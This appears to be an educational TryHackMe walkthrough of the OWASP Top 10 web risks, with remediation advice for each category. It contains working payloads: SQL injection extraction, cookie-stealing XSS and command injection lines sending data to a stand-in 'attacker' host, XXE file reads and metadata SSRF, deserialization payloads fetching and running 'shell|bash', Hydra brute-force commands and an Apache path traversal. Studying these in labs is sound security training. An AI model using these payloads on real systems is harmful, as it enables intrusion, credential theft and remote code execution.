# TryHackMe — OWASP Top 10

| Information | Details |
|-------------|---------|
| **Room** | OWASP Top 10 |
| **Difficulty** | Beginner |
| **Type** | Walkthrough / Educational |
| **Key Skills** | Web vulnerability fundamentals, OWASP Top 10 categories |

---

## Overview

The OWASP Top 10 is a standard awareness document representing the ten most critical web application security risks. This TryHackMe room provides practical exercises for each category. Understanding these vulnerabilities is foundational for any penetration tester.

---

## 1. Injection

**Description:** Injection flaws occur when untrusted data is sent to an interpreter as part of a command or query. SQL injection is the most common, but OS command injection, LDAP injection, and XPath injection also fall under this category.

### SQL Injection Walkthrough

**Detection:** Inject a single quote into the search parameter:

```
http://target/item?id=1'
```

If the application returns a database error, it's vulnerable — the input is being directly incorporated into the SQL query without sanitization.

**Exploitation — Extracting data:**

```sql
-- Determine number of columns
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
-- Keep incrementing until error → number of columns found

-- Union-based extraction
' UNION SELECT 1,2,3-- -
' UNION SELECT username,password,3 FROM users-- -

-- Extract database names (MySQL)
' UNION SELECT schema_name,2,3 FROM information_schema.schemata-- -

-- Extract table names
' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema='app_db'-- -

-- Extract column names
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'-- -

-- Extract credentials
' UNION SELECT username,password,3 FROM users-- -
```

**OS Command Injection:**

```bash
# In a ping functionality:
127.0.0.1; whoami
127.0.0.1 && whoami
127.0.0.1 | whoami

# Blind command injection (no direct output):
127.0.0.1; whoami > /tmp/output
127.0.0.1; curl http://attacker/$(whoami)
127.0.0.1; nslookup $(whoami).attacker.com
```

**Remediation:**
- Use parameterized queries (prepared statements)
- Validate and sanitize all input
- Use ORMs that abstract SQL queries
- Apply least privilege to database accounts

---

## 2. Broken Authentication

**Description:** Authentication vulnerabilities allow attackers to compromise passwords, keys, session tokens, or exploit implementation flaws to assume other users' identities.

### Brute Force Attack

```bash
# Hydra brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt <target> http-post-form "/login:username=^USER^&password=^PASS^:Incorrect password"

# Credential stuffing with known username
hydra -l molly -P /usr/share/wordlists/rockyou.txt <target> http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect"
```

### Session Hijacking

```
# If session cookie is predictable or leaked:
1. Obtain another user's session cookie (via XSS, network sniffing, etc.)
2. Replace your cookie with the stolen one
3. Refresh the page — you are now authenticated as the other user
```

**Remediation:**
- Implement multi-factor authentication
- Use strong session management with random, long tokens
- Implement account lockout after failed attempts
- Regenerate session ID after login
- Set proper cookie flags (HttpOnly, Secure, SameSite)

---

## 3. Sensitive Data Exposure

**Description:** When applications don't properly protect sensitive data (passwords, credit cards, health records), attackers can steal or modify it.

### Common Exposures

```bash
# Exposed .git directory
curl http://target/.git/HEAD
# If accessible, download the entire repository:
git-dumper http://target/.git/ output_dir

# Exposed .env file (Laravel/Node.js)
curl http://target/.env
# Contains: DB_PASSWORD, APP_KEY, API_KEYS

# Exposed phpinfo()
curl http://target/phpinfo.php

# Exposed debug mode
curl http://target/_debugbar
curl http://target/debug

# Unencrypted communication
# Check if HTTP redirects to HTTPS
# Check for mixed content
# Check SSL certificate validity
```

**Remediation:**
- Encrypt all sensitive data at rest and in transit (TLS)
- Don't store sensitive data unnecessarily
- Use strong, up-to-date cryptographic algorithms
- Disable directory listing and debug modes in production
- Use proper access controls for sensitive files

---

## 4. XML External Entities (XXE)

**Description:** XXE vulnerabilities occur when applications parse XML input that contains references to external entities. Attackers can use this to read files, perform SSRF, or cause DoS.

### XXE Attack

**Detection — Test if XML input is processed:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe "test">
]>
<root>&xxe;</root>
```

If "test" appears in the response, the application processes XML entities.

**File read via XXE:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

**SSRF via XXE:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

**Blind XXE (no direct output):**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/leak?data=/etc/passwd">
]>
<root>&xxe;</root>
```

**Remediation:**
- Disable DTD processing entirely if not needed
- Disable external entity resolution
- Use JSON instead of XML where possible
- Implement proper input validation

---

## 5. Broken Access Control

**Description:** Restrictions on what authenticated users are allowed to do are not properly enforced. Attackers can exploit these flaws to access unauthorized functionality or data.

### IDOR (Insecure Direct Object Reference)

```
# Access another user's data by changing the ID
http://target/api/user/1/profile    → /api/user/2/profile
http://target/download?file=1.pdf   → /download?file=2.pdf
```

### Forced Browsing

```
# Access admin pages directly without proper authorization
http://target/admin
http://target/admin/dashboard
http://target/api/admin/users
```

### Privilege Escalation

```bash
# Modify role in request
# Original: {"username":"user","role":"user"}
# Modified: {"username":"user","role":"admin"}

# Change user ID in JWT token
# Decode JWT, modify payload, re-sign (or use "none" algorithm)
```

**Remediation:**
- Deny by default (except for public resources)
- Implement access control checks on every request
- Use server-side enforcement, not client-side
- Log and alert on access control failures
- Rate limit API access

---

## 6. Security Misconfiguration

**Description:** Security misconfiguration is the most common issue. It includes misconfigured permissions, unnecessary services enabled, default accounts, and overly informative error messages.

### Common Misconfigurations

```bash
# Default credentials
admin:admin
admin:password
root:root

# Directory listing enabled
# Visit: http://target/uploads/ → lists all files

# Unnecessary HTTP methods
curl -X OPTIONS http://target -v
# If PUT, DELETE, TRACE are enabled unnecessarily

# Verbose error messages
# Input: ' in parameter
# Output: "You have an error in your SQL syntax; check the manual for your MySQL server version..."
# Reveals: Database type, version, query structure

# Missing security headers
curl -I http://target
# Missing: X-Frame-Options, X-Content-Type-Options, Content-Security-Policy, Strict-Transport-Security
```

**Remediation:**
- Hardening process for all systems (remove unused features, disable directory listing)
- Review and update configurations for all security notes and patches
- Segmented application architecture between components
- Send security directives to clients (security headers)

---

## 7. Cross-Site Scripting (XSS)

**Description:** XSS flaws occur when untrusted data is included in a web page without proper validation or escaping, allowing attackers to execute scripts in the victim's browser.

### Reflected XSS

```html
<!-- Injected via URL parameter, reflected in response -->
http://target/search?q=<script>alert('XSS')</script>
http://target/search?q=<script>alert(document.cookie)</script>

<!-- Filter bypass -->
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
"><script>alert(1)</script>
```

### Stored XSS

```html
<!-- Injected via form, stored in database, displayed to all users -->
<!-- In a comment field: -->
<script>fetch('http://attacker/steal?cookie='+document.cookie)</script>

<!-- In a username field: -->
<img src=x onerror="new Image().src='http://attacker/?c='+document.cookie">
```

### DOM-based XSS

```html
<!-- Vulnerability is in client-side JavaScript -->
<!-- Example: document.write(location.hash) -->
http://target/page#<img src=x onerror=alert(1)>
```

**Remediation:**
- Output encoding based on context (HTML, JavaScript, URL, CSS)
- Input validation (whitelist approach)
- Content Security Policy (CSP) headers
- Use modern frontend frameworks that auto-escape

---

## 8. Insecure Deserialization

**Description:** Insecure deserialization occurs when untrusted data is used to instantiate objects without proper validation, potentially leading to remote code execution.

### PHP Deserialization

```php
// Vulnerable code:
$data = unserialize($_COOKIE['user']);

// Crafted payload:
class User {
    public $role = 'admin';
}
$payload = serialize(new User());
// Set cookie: user=O:4:"User":1:{s:4:"role";s:5:"admin";}
```

### Java Deserialization

```bash
# Use ysoserial to generate payloads
java -jar ysoserial.jar CommonsCollections1 'curl http://attacker/shell.sh|bash' | base64 -w0

# Common gadgets: CommonsCollections, Spring, Groovy, etc.
```

### Python Pickle Deserialization

```python
import pickle
import os

class Malicious:
    def __reduce__(self):
        return (os.system, ('curl http://attacker/shell|bash',))

payload = pickle.dumps(Malicious())
```

**Remediation:**
- Don't accept serialized objects from untrusted sources
- Use digital signatures to verify data integrity
- Implement integrity checks on serialized data
- Use simple data formats (JSON) instead of serialized objects

---

## 9. Using Components with Known Vulnerabilities

**Description:** Applications using libraries, frameworks, or other software with known vulnerabilities can be easily exploited.

### Detection

```bash
# Check application technology stack
whatweb http://target

# Identify library versions from HTTP headers, JavaScript files, etc.

# Search for vulnerabilities
searchsploit <library> <version>

# Check CVE databases
# https://cve.mitre.org/
# https://www.cvedetails.com/
# https://nvd.nist.gov/

# Use npm audit, pip audit, etc.
npm audit
pip audit
```

**Example — Exploiting outdated Apache:**
```bash
# Apache 2.4.49 — Path Traversal (CVE-2021-41773)
curl http://target/cgi-bin/.%2e/%2e%2e/%2e%2e/etc/passwd

# Apache 2.4.50 — Path Traversal bypass
curl http://target/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd
```

**Remediation:**
- Remove unused dependencies and features
- Continuously inventory component versions (client and server side)
- Monitor for vulnerabilities (CVE, NVD)
- Only obtain components from official sources over secure links
- Monitor for libraries that are unmaintained or don't create security patches

---

## 10. Insufficient Logging & Monitoring

**Description:** Without logging and monitoring, breaches cannot be detected. Insufficient logging, detection, monitoring, and active response allows attackers to further attack systems and maintain persistence.

### What to Log

```
- All login failures (brute force detection)
- Access control failures (privilege escalation attempts)
- Server-side input validation failures (injection attempts)
- All administrative actions
- All privilege escalations
```

### Attack Scenario

```
1. Attacker probes for vulnerabilities (no logs = no detection)
2. Attacker finds SQL injection (no WAF alerts = no detection)
3. Attacker extracts data over days (no anomaly detection = no detection)
4. Data is sold on dark web (breach discovered months later by third party)
```

**Remediation:**
- Log all login, access control, and input validation failures
- Ensure logs are in a format easily consumed by log management solutions
- Ensure high-value transactions have an audit trail with integrity controls
- Establish effective monitoring and alerting for suspicious activity
- Establish an incident response and recovery plan

---

## Key Learning Points

1. **OWASP Top 10 is the baseline, not the ceiling** — These are the most common vulnerabilities, but not the only ones. A thorough pentest goes beyond the Top 10.

2. **Vulnerabilities chain together** — XSS leads to cookie theft, which leads to account takeover, which leads to data exposure. No vulnerability exists in isolation.

3. **Input validation is the root cause** — Injection, XSS, XXE, and deserialization all stem from insufficient input validation. If you validate and sanitize all input properly, you eliminate the majority of the Top 10.

4. **Defense in depth** — No single control is sufficient. Layer your defenses: input validation, output encoding, WAF, monitoring, access controls, encryption.

5. **Security is a process, not a product** — You can't buy a product that makes you secure. Security requires continuous assessment, monitoring, and improvement.
